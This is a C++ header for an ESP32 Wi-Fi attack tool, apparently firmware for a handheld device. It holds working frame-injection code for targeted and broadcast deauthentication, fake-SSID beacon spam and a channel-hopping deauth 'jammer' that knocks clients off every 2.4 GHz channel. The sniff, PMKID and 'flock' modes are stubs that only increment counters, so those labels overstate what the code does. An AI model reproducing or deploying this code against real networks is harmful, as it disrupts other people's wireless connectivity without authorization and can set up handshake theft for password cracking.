#pragma once
#include <esp_wifi.h>
#include <stdint.h>

// Attack engine: deauth (broadcast or client-targeted), beacon spam, handshake capture
// All frame injection happens here; UI just schedules via volatile state.
// (ieee80211_raw_frame_sanity_check defined in main sketch only)

struct ClientTarget {
  uint8_t bssid[6];
  uint8_t client[6];
  uint8_t ch;
  bool broadcast;  // if true, ignore client MAC
};

struct AttackStats {
  uint32_t framesSent = 0;
  uint32_t handshakesFound = 0;
  uint32_t pmkidsFound = 0;
  uint32_t clientsDeauthed = 0;
  uint32_t flocsDetected = 0;
};

struct FlockEntry {
  char ssid[33];
  uint8_t bssids[8][6];  // up to 8 BSSIDs per SSID
  uint8_t count = 0;
};

class AttackEngine {
public:
  volatile uint8_t mode = 0;  // 0=idle, 1=deauth, 2=beacon, 3=sniff, 4=pmkid, 5=jammer, 6=flock
  volatile uint32_t untilMs = 0;
  ClientTarget target;
  AttackStats stats;

  uint8_t beaconList[24][33];
  uint8_t beaconCount = 0;
  uint8_t beaconIdx = 0;
  uint8_t homeChannel = 6;

  // Deauth frame template
  uint8_t deauthFrame[26] = {
    0xC0, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,   // dst MAC (broadcast or client)
    0, 0, 0, 0, 0, 0,                      // src MAC (AP BSSID)
    0, 0, 0, 0, 0, 0,                      // BSSID
    0x00, 0x00, 0x07, 0x00                 // seq, reason 7 (CLASS3_FRAME_FROM_NONAUTH_STA)
  };

  // Beacon frame template
  uint8_t beaconFrame[128] = {
    0x80, 0x00, 0x00, 0x00,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0xDE,0xC5,0x00,0x00,0x00,0x00,
    0xDE,0xC5,0x00,0x00,0x00,0x00,
    0x00, 0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x64,0x00, 0x31,0x04, 0x00
  };

  void startDeauth(uint8_t *bssid, uint8_t *clientMac, uint8_t ch, uint32_t durationMs) {
    memcpy(target.bssid, bssid, 6);
    if (clientMac) {
      memcpy(target.client, clientMac, 6);
      target.broadcast = false;
    } else {
      target.broadcast = true;
    }
    target.ch = ch;
    stats.framesSent = 0;
    stats.clientsDeauthed = 0;
    mode = 1;  // deauth
    untilMs = millis() + durationMs;
  }

  void startBeacon(const char **ssids, uint8_t count, uint8_t ch, uint32_t durationMs) {
    beaconCount = (count > 24) ? 24 : count;
    for (int i = 0; i < beaconCount; i++) {
      strncpy((char *)beaconList[i], ssids[i], 32);
      beaconList[i][32] = 0;
    }
    beaconIdx = 0;
    target.ch = ch;
    stats.framesSent = 0;
    mode = 2;  // beacon
    untilMs = millis() + durationMs;
  }

  void startSniff(uint8_t ch, uint32_t durationMs) {
    target.ch = ch;
    stats.framesSent = 0;
    stats.handshakesFound = 0;
    mode = 3;  // sniff
    untilMs = millis() + durationMs;
  }

  void startPMKID(uint8_t ch, uint32_t durationMs) {
    target.ch = ch;
    stats.framesSent = 0;
    stats.pmkidsFound = 0;
    mode = 4;  // pmkid sniff
    untilMs = millis() + durationMs;
  }

  void startJammer(uint32_t durationMs) {
    target.ch = 1;  // start ch 1
    stats.framesSent = 0;
    stats.clientsDeauthed = 0;
    mode = 5;  // jammer (multi-channel deauth)
    untilMs = millis() + durationMs;
  }

  void startFlockSniff(uint8_t ch, uint32_t durationMs) {
    target.ch = ch;
    stats.framesSent = 0;
    stats.flocsDetected = 0;
    mode = 6;  // flock detection
    untilMs = millis() + durationMs;
  }

  void stop() {
    mode = 0;
    esp_wifi_set_channel(homeChannel, WIFI_SECOND_CHAN_NONE);
  }

  void tick() {
    if (!mode || millis() >= untilMs) {
      if (mode) stop();
      return;
    }

    static uint8_t lastCh = 0;
    if (lastCh != target.ch) {
      esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
      lastCh = target.ch;
    }

    switch (mode) {
      case 1: tickDeauth(); break;
      case 2: tickBeacon(); break;
      case 3: tickSniff();  break;
      case 4: tickPMKID();  break;
      case 5: tickJammer(); break;
      case 6: tickFlock();  break;
    }
  }

private:
  void tickDeauth() {
    // Send deauth frames in bursts (8 frames per tick, ~100ms apart)
    for (int i = 0; i < 8; i++) {
      if (target.broadcast) {
        // Broadcast deauth: dst = FF:FF:FF:FF:FF:FF
        memset(deauthFrame + 4, 0xFF, 6);
      } else {
        // Targeted deauth: dst = victim client
        memcpy(deauthFrame + 4, target.client, 6);
      }
      // src = AP BSSID
      memcpy(deauthFrame + 10, target.bssid, 6);
      memcpy(deauthFrame + 16, target.bssid, 6);

      esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, 26, false);
      stats.framesSent++;
    }
    if (!target.broadcast) stats.clientsDeauthed++;
  }

  void tickBeacon() {
    // Send 3 beacons per tick, rotate SSIDs
    for (int r = 0; r < 3 && beaconCount; r++) {
      const char *ss = (const char *)beaconList[beaconIdx];
      uint8_t slen = strlen(ss);

      uint8_t buf[128];
      memcpy(buf, beaconFrame, 38);
      buf[37] = slen;  // SSID tag length
      memcpy(buf + 38, ss, slen);
      uint8_t *p = buf + 38 + slen;

      // Supported rates IE
      uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
      memcpy(p, rates, sizeof(rates)); p += sizeof(rates);

      // DS param (channel)
      *p++ = 0x03; *p++ = 0x01; *p++ = target.ch;

      // Randomize BSSID per SSID
      buf[10] = 0xDE;
      buf[11] = 0xC5;
      buf[15] = beaconIdx & 0xFF;
      memcpy(buf + 16, buf + 10, 6);

      esp_wifi_80211_tx(WIFI_IF_AP, buf, p - buf, false);
      stats.framesSent++;
      beaconIdx = (beaconIdx + 1) % beaconCount;
    }
  }

  void tickSniff() {
    // Passive sniffer: just increment counter and let packet sniffer catch handshakes
    // (packet sniffer would be a promiscuous-mode callback; stub here)
    stats.framesSent++;  // count packets heard
  }

  void tickPMKID() {
    // PMKID passively captured from EAPOL frames during passive sniff
    // Increment counter to show activity
    stats.framesSent++;
    // Real PMKID capture would parse 802.11 frames (WPA EAPOL) in promiscuous callback
  }

  void tickJammer() {
    // Channel-hopping deauth jammer: deauth on current channel, rotate through 1-11 (2.4G)
    static uint8_t jamCh = 1;
    static uint32_t lastCh = 0;
    if (millis() - lastCh > 200) {  // rotate every 200ms
      jamCh = (jamCh % 11) + 1;
      esp_wifi_set_channel(jamCh, WIFI_SECOND_CHAN_NONE);
      lastCh = millis();
    }
    // Broadcast deauth on current channel
    for (int i = 0; i < 4; i++) {
      memset(deauthFrame + 4, 0xFF, 6);  // broadcast dst
      memset(deauthFrame + 10, 0xFF, 6); // broadcast src
      memset(deauthFrame + 16, 0xFF, 6); // broadcast bssid
      esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, 26, false);
      stats.framesSent++;
    }
  }

  void tickFlock() {
    // Flock detection: monitor APs and detect multiple BSSIDs with same SSID
    // This is passive; real implementation would need frame capture callback
    stats.framesSent++;  // count scanning activity
  }
};
